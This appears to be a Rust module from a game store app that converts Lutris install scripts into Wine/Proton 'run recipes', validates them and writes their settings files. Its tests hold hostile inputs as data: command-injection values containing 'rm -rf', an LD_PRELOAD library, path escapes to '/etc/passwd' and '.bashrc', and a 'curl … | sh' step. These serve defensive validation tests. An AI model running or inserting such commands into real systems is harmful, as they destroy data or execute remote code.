    let slug = text(one.get("game_slug"));
    let mut recipe = RunRecipe {
        format: FORMAT,
        id: slug.chars().filter(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || *c == '-').collect(),
        name: text(one.get("name")),
        ..RunRecipe::default()
    };
    // The installer it fetches: by its file's name, and by the folder it lies in.
    let mut installer_key = String::new();
    for file in script.get("files").and_then(|f| f.as_array()).into_iter().flatten() {
        for (key, address) in file.as_object().into_iter().flatten() {
            let address = match address {
                serde_json::Value::String(text) => text.clone(),
                other => text(other.get("url")),
            };
            let path = address.split(['?', '#']).next().unwrap_or("");
            let name = path.rsplit('/').next().unwrap_or("").to_string();
            // The installer is the file the script runs: by its name where its address
            // ends in one, else by where it is fetched from ("…/getInstaller?os=win").
            let run = script.get("installer").and_then(|i| i.as_array()).is_some_and(|steps| {
                steps.iter().any(|step| text(step.get("task").and_then(|t| t.get("executable"))) == *key)
            });
            let exe = name.to_lowercase().ends_with(".exe");
            if address.starts_with("https://") && (exe || run) && installer_key.is_empty() {
                installer_key = key.clone();
                match exe {
                    true => {
                        recipe.addresses.push(address[..path.len() - name.len()].to_string());
                        recipe.installers.push(name);
                    }
                    false => recipe.addresses.push(path[..path.len() - name.len()].to_string()),
                }
            } else {
                left_out.push(format!("a file it fetches: {key} from {address}"));
            }
        }
    }
    // Inside its Windows, as a run recipe writes paths.
    let within = |path: &str| -> String {
        path.replace("$GAMEDIR/", "").replace("$USER", "{user}").trim_start_matches('/').to_string()
    };
    for step in script.get("installer").and_then(|i| i.as_array()).into_iter().flatten() {
        if let Some(file) = step.get("write_file") {
            recipe.files.push(Written { path: within(&text(file.get("file"))), content: text(file.get("content")) });
            continue;
        }
        // A settings file written as JSON: the same, written out.
        if let Some(file) = step.get("write_json") {
            let content = file.get("data").and_then(|data| serde_json::to_string_pretty(data).ok()).unwrap_or_default();
            recipe.files.push(Written { path: within(&text(file.get("file"))), content: content + "\n" });
            continue;
        }
        let task = step.get("task");
        match text(task.and_then(|t| t.get("name"))).as_str() {
            "create_prefix" => {}
            "winetricks" => {
                recipe.winetricks.extend(text(task.and_then(|t| t.get("app"))).split_whitespace().map(str::to_string));
            }
            "wineexec"
                if text(task.and_then(|t| t.get("executable"))) == installer_key && !installer_key.is_empty() =>
            {
                let said = text(task.and_then(|t| t.get("args")));
                if !said.is_empty() {
                    recipe.installer_arguments = Some(said.split_whitespace().map(str::to_string).collect());
                }
            }
            _ => left_out.push(format!("a step a run recipe cannot say: {step}")),
        }
    }
    recipe.winetricks.dedup();
    let program = within(&text(script.get("game").and_then(|g| g.get("exe"))));
    if !program.is_empty() {
        recipe.program = Some(program);
    }
    for (libraries, how) in
        script.get("wine").and_then(|w| w.get("overrides")).and_then(|o| o.as_object()).into_iter().flatten()
    {
        let how = match how.as_str().unwrap_or("") {
            "n" => "native".to_string(),
            "b" => "builtin".to_string(),
            "n,b" => "native,builtin".to_string(),
            "b,n" => "builtin,native".to_string(),
            "d" | "" => "disabled".to_string(),
            other => other.to_string(),
        };
        recipe.overrides.insert(libraries.clone(), how);
    }
    for (name, value) in
        script.get("system").and_then(|s| s.get("env")).and_then(|e| e.as_object()).into_iter().flatten()
    {
        let allowed = may_set(name);
        match (allowed, value.as_str()) {
            (true, Some(value)) => drop(recipe.environment.insert(name.clone(), value.to_string())),
            _ => left_out.push(format!("a setting a run recipe may not set: {name}")),
        }
    }
    for other in ["wine", "system"] {
        for (key, value) in script.get(other).and_then(|w| w.as_object()).into_iter().flatten() {
            if !matches!(key.as_str(), "overrides" | "env") {
                left_out.push(format!("{other}.{key}: {value}"));
            }
        }
    }
    recipe.notes = "Started from Lutris's install script. Not yet run by whoever wrote this recipe.".to_string();
    Ok((recipe, left_out))
}

/// Write a recipe's files into a program's Windows. Nothing outside it is touched:
/// each path was checked to lie inside, and is checked again against the folder.
/// With `keep`, a file that is there already is left as it is: for a recipe the person
/// did not choose, whose program may have been set up and used before.
pub fn write_files(recipe: &RunRecipe, prefix: &Path, keep: bool) -> Result<()> {
    for file in &recipe.files {
        // Proton's Windows user is always called this.
        let path = file.path.replace("{user}", "steamuser");
        if !inside(&path) {
            return Err(Error::Unsupported(format!(
                "The run recipe names a file outside the program's folder: {path}"
            )));
        }
        let target = prefix.join(&path);
        if keep && target.exists() {
            continue;
        }
        if let Some(parent) = target.parent() {
            std::fs::create_dir_all(parent)?;
        }
        std::fs::write(&target, &file.content)?;
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    pub(crate) const UBISOFT: &str = r#"{
      "format": 1, "id": "ubisoft-connect", "name": "Ubisoft Connect",
      "installers": ["UbisoftConnectInstaller.exe"],
      "addresses": ["https://ubistatic3-a.akamaihd.net/orbit/launcher_installer/"],
      "proton": "ge",
      "winetricks": ["d3dcompiler_43", "corefonts"],
      "overrides": { "nvapi,nvapi64": "disabled" },
      "environment": { "PROTON_ENABLE_NVAPI": "0" },
      "installer_arguments": ["/S"],
      "program": "drive_c/Program Files (x86)/Ubisoft/Ubisoft Game Launcher/UbisoftConnect.exe",
      "files": [ { "path": "drive_c/users/{user}/AppData/Local/Ubisoft Game Launcher/settings.yaml",
                   "content": "overlay:\n  enabled: false\n" } ],
      "notes": "Its overlay is switched off: it does not draw under Proton."
    }"#;

    fn ubisoft() -> RunRecipe {
        serde_json::from_str(UBISOFT).unwrap()
    }

    #[test]
    fn a_run_recipe_is_read_and_found_for_its_installer() {
        let recipe = ubisoft();
        assert_eq!(recipe.problem(), None);
        assert!(recipe.is_for("ubisoftconnectinstaller.EXE", "https://example.com/x"));
        assert!(recipe.is_for("setup.exe", "https://ubistatic3-a.akamaihd.net/orbit/launcher_installer/setup.exe"));
        assert!(!recipe.is_for("setup.exe", "https://example.com/setup.exe"));
        assert_eq!(recipe.overrides_setting(), "nvapi,nvapi64=d");
        // A star stands for part of a name.
        let mut battle = recipe.clone();
        battle.installers = vec!["Battle.net-Setup*.exe".into()];
        battle.addresses.clear();
        assert!(battle.is_for("battle.net-setup-enUS.exe", "") && battle.is_for("Battle.net-Setup.exe", ""));
        assert!(!battle.is_for("battle.net-setup.exe.torrent", "") && !battle.is_for("other-setup.exe", ""));
        // Written out, it reads back the same.
        assert_eq!(shelf(&as_shelf(std::slice::from_ref(&recipe))).unwrap(), [recipe]);
        // Every recipe that comes with Crumpet Market is usable.
        let raw: Shelf = serde_json::from_str(include_str!("../data/run-recipes.json")).unwrap();
        assert_eq!(bundled().len(), raw.recipes.len());
    }

    /// A copy for other versions stands beside one for this; a copy this version
    /// cannot read leaves the one that last worked in use; and the list older
    /// releases read is fetched where the newer is not there.
    #[test]
    fn run_recipes_are_read_by_version_and_the_last_good_copy_stands() {
        let leak = |text: String| -> &'static str { Box::leak(text.into_boxed_str()) };
        let newer =
            UBISOFT.replacen(r#""format": 1,"#, r#""format": 1, "fetch": ">=99.0.0", "proton": "standard","#, 1);
        let newer = newer.replacen(r#""proton": "ge","#, "", 1);
        let older = UBISOFT.replacen(r#""format": 1,"#, r#""format": 1, "fetch": "<99.0.0","#, 1);
        let list = format!(r#"{{ "format": 2, "recipes": [ {newer}, {older} ] }}"#);
        let read = listed(&list, VERSION_HERE).unwrap();
        assert_eq!(read.chosen.iter().map(|r| r.proton.as_deref()).collect::<Vec<_>>(), [Some("ge")]);
        assert_eq!(listed(&list, "99.1.0").unwrap().chosen[0].proton.as_deref(), Some("standard"));
        assert!(list_problems(&list, VERSION_HERE).is_empty());
        // Two copies for every version are a mistake the checks name.
        let both = format!(r#"{{ "format": 2, "recipes": [ {newer}, {UBISOFT} ] }}"#);
        assert_eq!(list_problems(&both, VERSION_HERE).len(), 1);

        let dir = std::env::temp_dir().join(format!("crumpet-kept-run-{}", std::process::id()));
        let (own, kept) = (dir.join("own"), dir.join("run-recipes-kept.json"));
        let offered = |at: &'static str, list: String| {
            let mut web = crate::recipe::tests::Web::default();
            web.pages.insert(at, leak(list));
            let offers = offers_kept(&web, &own, Some(&kept), "UbisoftConnectInstaller.exe", "https://example.com/");
            offers.into_iter().find(|offer| offer.recipe.id == "ubisoft-connect").map(|offer| offer.recipe)
        };
        let mended = UBISOFT.replacen(r#""proton": "ge","#, r#""proton": "standard","#, 1);
        let first = offered(SHARED_BEFORE, format!(r#"{{ "format": 1, "recipes": [ {mended} ] }}"#)).unwrap();
        assert_eq!(first.proton.as_deref(), Some("standard"));
        // Then in a form this copy does not read: the mended copy that last worked, not
        // the one that came with Crumpet Market.
        let unreadable = UBISOFT.replacen(r#""format": 1,"#, r#""format": 9,"#, 1);
        let then = offered(SHARED, format!(r#"{{ "format": 2, "recipes": [ {unreadable} ] }}"#)).unwrap();
        assert_eq!(then.proton.as_deref(), Some("standard"));
        let _ = std::fs::remove_dir_all(dir);
    }

    /// The version these tests read lists as: this one.
    const VERSION_HERE: &str = crate::published::VERSION;

    #[test]
    fn a_run_recipe_can_say_what_but_never_how() {
        let wrong = |change: &dyn Fn(&mut RunRecipe)| {
            let mut recipe = ubisoft();
            change(&mut recipe);
            recipe.problem().unwrap_or_default()
        };
        // No setting of the system's own, and none of the store's.
        assert!(wrong(&|r| drop(r.environment.insert("LD_PRELOAD".into(), "/tmp/x.so".into()))).contains("may set"));
        assert!(wrong(&|r| drop(r.environment.insert("PATH".into(), "/tmp".into()))).contains("may set"));
        assert!(wrong(&|r| drop(r.environment.insert("WINEPREFIX".into(), "/".into()))).contains("may set"));
        assert!(wrong(&|r| drop(r.environment.insert("PROTON_LOG".into(), "1\nrm -rf".into()))).contains("not text"));
        // No piece that is more than a name, no override that is more than a word.
        assert!(wrong(&|r| r.winetricks.push("vcrun2019; rm -rf ~".into())).contains("winetricks piece"));
        assert!(wrong(&|r| drop(r.overrides.insert("d3d11".into(), "n;sh".into()))).contains("override"));
        // No file and no program outside its own Windows.
        assert!(wrong(&|r| r.files[0].path = "drive_c/../../.bashrc".into()).contains("inside its Windows"));
        assert!(wrong(&|r| r.files[0].path = "/etc/passwd".into()).contains("inside its Windows"));
        assert!(wrong(&|r| r.program = Some("drive_c/../run.exe".into())).contains("\"program\""));
        assert!(wrong(&|r| r.program = Some("drive_c/x.sh".into())).contains("\"program\""));
        // None of Windows' own programs, wherever a copy of one lies, and however it is
        // written: they run what they are told.
        for path in [
            "drive_c/windows/system32/cmd.exe",
            "drive_c/Windows/notepad.exe",
            "drive_c/WINDOWS./notepad.exe",
            "drive_c/Program Files/App/PowerShell.exe",
            "drive_c/Program Files/App/cmd .exe",
        ] {
            assert!(wrong(&|r| r.program = Some(path.into())).contains("not one of Windows' own"), "{path}");
        }
        assert!(may_be_the_program("drive_c/Program Files/Command Center/Command Center.exe"));
        // Files are settings: none that is run, by the person or by Windows.
        for path in [
            "drive_c/Program Files/App/start.bat",
            "drive_c/Program Files/App/App.EXE",
            "drive_c/Program Files/App/script.vbs. ",
            "drive_c/windows/win.ini",
            "drive_c/users/{user}/AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup/a.txt",
        ] {
            assert!(wrong(&|r| r.files[0].path = path.into()).contains("file of settings"), "{path}");
        }
        for path in ["drive_c/Program Files/App/app.ini", "drive_c/users/{user}/AppData/Roaming/App/config"] {
            assert_eq!(wrong(&|r| r.files[0].path = path.into()), "", "{path}");
        }
        // It must say what it is for, and in a form this Crumpet Market reads.
        assert!(wrong(&|r| {
            r.installers.clear();
            r.addresses.clear();
        })
        .contains("which installer"));
        // A setting that names something to run, load or write is not one of how a
        // program behaves, whatever its name begins with.
        for name in [
            "PROTON_REMOTE_DEBUG_CMD",
            "SDL_DYNAMIC_API",
            "PROTON_LOG_DIR",
            "DXVK_CONFIG_FILE",
            "MESA_SHADER_CACHE_DIR",
            "WINEDLLPATH",
            "LD_PRELOAD",
        ] {
            let said = wrong(&|r| drop(r.environment.insert(name.into(), "x".into())));
            assert!(said.contains("may set"), "{name}: {said}");
        }
        for name in ["PROTON_ENABLE_NVAPI", "DXVK_ASYNC", "WINE_LARGE_ADDRESS_AWARE", "__GL_SHADER_DISK_CACHE"] {
            assert!(may_set(name), "{name}");
        }
        assert!(wrong(&|r| r.installers = vec!["*".into()]).contains("file name"));
        assert!(wrong(&|r| r.addresses = vec!["https://".into()]).contains("address"));
        assert!(wrong(&|r| r.format = 9).contains("form 9"));
        assert!(wrong(&|r| r.proton = Some("mine".into())).contains("\"proton\""));
        assert!(wrong(&|r| r.umu = Some(Umu { id: "umu-1 && x".into(), store: "gog".into() })).contains("\"umu\""));
        // A word it does not know is not a recipe at all: nothing is quietly skipped.
        assert!(serde_json::from_str::<RunRecipe>(&UBISOFT.replacen("\"notes\"", "\"run\": \"sh x\", \"notes\"", 1))
            .is_err());
    }

    #[test]
    fn a_recipe_is_used_unasked_only_with_enough_weight_on_this_kind_of_system() {
        let offer = |id: &str, own: bool, votes: &[(&str, u32, u32)]| Offer {
            recipe: RunRecipe { id: id.into(), ..ubisoft() },
            own,
            record: (!votes.is_empty()).then(|| Record {
                issue: 4,
                last: String::new(),
                votes: votes
                    .iter()
                    .map(|(system, works, fails)| Tally { system: system.to_string(), works: *works, fails: *fails })
                    .collect(),
            }),
        };
        let id = |picked: Option<&Offer>| picked.map(|offer| offer.recipe.id.clone());
        // Nobody has said anything, or too few have: it is offered, not used.
        let quiet = [offer("new", false, &[]), offer("two", false, &[("arch", 2, 0)])];
        assert_eq!(id(pick(&quiet, None, "arch")), None);
        // Enough on Arch is not enough on Fedora, and many against undo many for.
        let weighed = [
            offer("argued", false, &[("arch", 5, 2)]),
            offer("liked", false, &[("arch", 4, 1), ("fedora", 1, 0)]),
            offer("loved", false, &[("arch", 9, 0)]),
        ];
        assert_eq!(id(pick(&weighed, None, "arch")).as_deref(), Some("loved"));
        assert_eq!(id(pick(&weighed, None, "fedora")), None);
        assert!(
            !weighed[0].record.as_ref().unwrap().enough("arch") && weighed[1].record.as_ref().unwrap().enough("arch")
        );
        // A launcher's own recipe needs no such weight, on any system, until enough say that
        // it fails there. One that people weighed comes first, and so does "No recipe".
        let launcher = [offer("new", false, &[]), offer("battle-net", false, &[("arch", 1, 3), ("fedora", 0, 2)])];
        assert_eq!(id(pick(&launcher, None, "debian")).as_deref(), Some("battle-net"));
        assert_eq!(id(pick(&launcher, None, "fedora")).as_deref(), Some("battle-net"));
        assert_eq!(id(pick(&launcher, None, "arch")), None);
        assert_eq!(id(pick(&launcher, Some(""), "debian")), None);
        let weighed_too = [launcher[1].clone(), offer("loved", false, &[("debian", 9, 0)])];
        assert_eq!(id(pick(&weighed_too, None, "debian")).as_deref(), Some("loved"));
        // The person's own comes before any of that, and what they chose before all:
        // another recipe, or none at all.
        let mut with_own = weighed.to_vec();
        with_own.insert(0, offer("mine", true, &[]));
        assert_eq!(id(pick(&with_own, None, "arch")).as_deref(), Some("mine"));
        assert_eq!(id(pick(&with_own, Some("argued"), "arch")).as_deref(), Some("argued"));
        assert_eq!(id(pick(&with_own, Some(""), "arch")), None);
        // A choice of one that is no longer offered is no choice.
        assert_eq!(id(pick(&weighed, Some("gone"), "arch")).as_deref(), Some("loved"));

        // The choice is kept per program, and can be taken back.
        let config = std::env::temp_dir().join(format!("bilby-runrecipe-choice-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&config);
        assert_eq!(chosen(&config, "a"), None);
        choose(&config, "a", Some("")).unwrap();
        choose(&config, "b", Some("loved")).unwrap();
        assert_eq!((chosen(&config, "a").as_deref(), chosen(&config, "b").as_deref()), (Some(""), Some("loved")));
        // Cut off half way, it still says what is whole in it, and goes on saying it.
        let file = choices_file(&config);
        let whole = std::fs::read_to_string(&file).unwrap();
        std::fs::write(&file, &whole[..whole.len() - 6]).unwrap();
        assert_eq!((chosen(&config, "a").as_deref(), chosen(&config, "b")), (Some(""), None));
        choose(&config, "b", Some("loved")).unwrap();
        assert_eq!(chosen(&config, "a").as_deref(), Some(""));
        choose(&config, "a", None).unwrap();
        assert_eq!((chosen(&config, "a"), chosen(&config, "b").as_deref()), (None, Some("loved")));
        let _ = std::fs::remove_dir_all(&config);

        // The published list carries what people said beside the recipes.
        let list = format!(
            r#"{{"format":1,"recipes":[{UBISOFT}],"records":{{"ubisoft-connect":{{"issue":12,"last":"2026-11-30","votes":[{{"system":"arch","works":3,"fails":1}}]}}}}}}"#
        );
        let said = records(&list);
        assert_eq!(said["ubisoft-connect"].on("arch"), (3, 1));
        assert_eq!((said["ubisoft-connect"].issue, said["ubisoft-connect"].everywhere()), (12, (3, 1)));
        assert_eq!(shelf(&list).unwrap().len(), 1);
        // A list published before a recipe shipped in this Crumpet Market does not hide it.
        let merged = with_bundled(shelf(&list).unwrap());
        assert_eq!(merged.len(), bundled().len());
        assert!(merged.iter().any(|recipe| recipe.id == "battle-net"));
    }

    #[test]
    fn a_lutris_script_becomes_a_draft_and_what_it_cannot_say_is_listed() {
        let lutris = r#"{"count":1,"results":[{"game_slug":"ubisoft-connect","name":"Ubisoft Connect","script":{
          "files":[{"uplay":"https://ubistatic3-a.akamaihd.net/orbit/launcher_installer/UbisoftConnectInstaller.exe"}],
          "game":{"exe":"drive_c/Program Files (x86)/Ubisoft/Ubisoft Game Launcher/UbisoftConnect.exe","prefix":"$GAMEDIR"},
          "installer":[
            {"task":{"name":"create_prefix","prefix":"$GAMEDIR"}},
            {"task":{"app":"d3dcompiler_43 corefonts","name":"winetricks","prefix":"$GAMEDIR"}},
            {"write_file":{"content":"overlay:\n  enabled: false","file":"$GAMEDIR/drive_c/users/$USER/AppData/Local/Ubisoft Game Launcher/settings.yaml"}},
            {"task":{"args":"/S","executable":"uplay","name":"wineexec"}},
            {"execute":{"command":"curl https://example.com/x | sh"}}],
          "wine":{"Audio":"alsa","overrides":{"nvapi,nvapi64":"disabled"}},
          "system":{"env":{"DXVK_HUD":"0","LD_PRELOAD":"/x.so"}}}}]}"#;
        let (recipe, left_out) = from_lutris(lutris, 0).unwrap();
        assert_eq!(recipe.problem(), None, "what comes out is a recipe in good form");
        assert_eq!((recipe.id.as_str(), recipe.name.as_str()), ("ubisoft-connect", "Ubisoft Connect"));
        assert_eq!(recipe.installers, ["UbisoftConnectInstaller.exe"]);
        assert_eq!(recipe.addresses, ["https://ubistatic3-a.akamaihd.net/orbit/launcher_installer/"]);
        assert_eq!(recipe.winetricks, ["d3dcompiler_43", "corefonts"]);
        assert_eq!(recipe.installer_arguments, Some(vec!["/S".to_string()]));
        assert_eq!(recipe.files[0].path, "drive_c/users/{user}/AppData/Local/Ubisoft Game Launcher/settings.yaml");
        assert_eq!(recipe.overrides.get("nvapi,nvapi64").map(String::as_str), Some("disabled"));
        assert_eq!(recipe.environment.get("DXVK_HUD").map(String::as_str), Some("0"));
        assert!(recipe.program.as_deref().unwrap().ends_with("UbisoftConnect.exe"));
        // The command it runs, the setting of the system's and the sound choice are
        // not taken over: they are listed, for a person to weigh.
        assert_eq!(left_out.len(), 3, "{left_out:?}");
        assert!(
            left_out.iter().any(|line| line.contains("curl"))
                && left_out.iter().any(|line| line.contains("LD_PRELOAD"))
        );
        assert!(from_lutris(lutris, 4).is_err() && from_lutris("[]", 0).is_err());
        // An installer whose address names no file is known by where it comes from,
        // and a settings file written as JSON is taken over.
        let battle = r#"{"results":[{"game_slug":"battlenet","name":"Battle.net","script":{
          "files":[{"setup":"https://www.battle.net/download/getInstallerForGame?os=win&version=LIVE"}],
          "game":{"exe":"$GAMEDIR/drive_c/Program Files (x86)/Battle.net/Battle.net Launcher.exe"},
          "installer":[{"write_json":{"data":{"Client":{"Sound":{"Enabled":"false"}}},"file":"$GAMEDIR/drive_c/users/$USER/AppData/Roaming/Battle.net/Battle.net.config"}},
                       {"task":{"executable":"setup","name":"wineexec"}}]}}]}"#;
        let (recipe, _) = from_lutris(battle, 0).unwrap();
        assert_eq!(recipe.problem(), None);
        assert_eq!(
            (recipe.addresses.as_slice(), recipe.installers.len()),
            (&["https://www.battle.net/download/".to_string()][..], 0)
        );
        assert!(recipe.files[0].content.contains("\"Enabled\": \"false\""), "{}", recipe.files[0].content);
    }

    #[test]
    fn its_files_are_written_inside_the_programs_windows_and_nowhere_else() {
        let prefix = std::env::temp_dir().join(format!("bilby-runrecipe-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&prefix);
        write_files(&ubisoft(), &prefix, false).unwrap();
        let written = prefix.join("drive_c/users/steamuser/AppData/Local/Ubisoft Game Launcher/settings.yaml");
        assert_eq!(std::fs::read_to_string(written).unwrap(), "overlay:\n  enabled: false\n");
        // One that got past the check some other way is still refused here.
        let mut escaping = ubisoft();
        escaping.files[0].path = "drive_c/../../escaped".into();
        assert!(write_files(&escaping, &prefix, false).is_err());
        assert!(!prefix.parent().unwrap().join("escaped").exists());
        let _ = std::fs::remove_dir_all(&prefix);
    }
}
